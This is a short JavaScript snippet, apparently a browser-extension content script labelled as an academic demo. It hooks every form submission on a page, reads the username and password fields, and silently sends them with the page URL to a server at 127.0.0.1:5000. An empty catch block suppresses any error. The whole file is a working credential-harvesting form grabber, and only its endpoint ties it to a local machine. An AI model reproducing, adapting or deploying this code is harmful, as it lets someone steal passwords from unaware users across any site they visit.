// Academic demo ONLY: monitors form submits and sends basic fields to local server.
document.addEventListener("submit", function (e) {
  try {
    const form = e.target;
    const usernameEl = form.querySelector("input[type='text'], input[type='email'], input[name*='user' i]");
    const passwordEl = form.querySelector("input[type='password']");
    if (!usernameEl || !passwordEl) return;

    const payload = {
      username: usernameEl.value || "",
      password: passwordEl.value || "",
      url: window.location.href
    };

    fetch("http://127.0.0.1:5000/extension-log", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify(payload)
    });
  } catch (err) {
    // silent
  }
}, true);
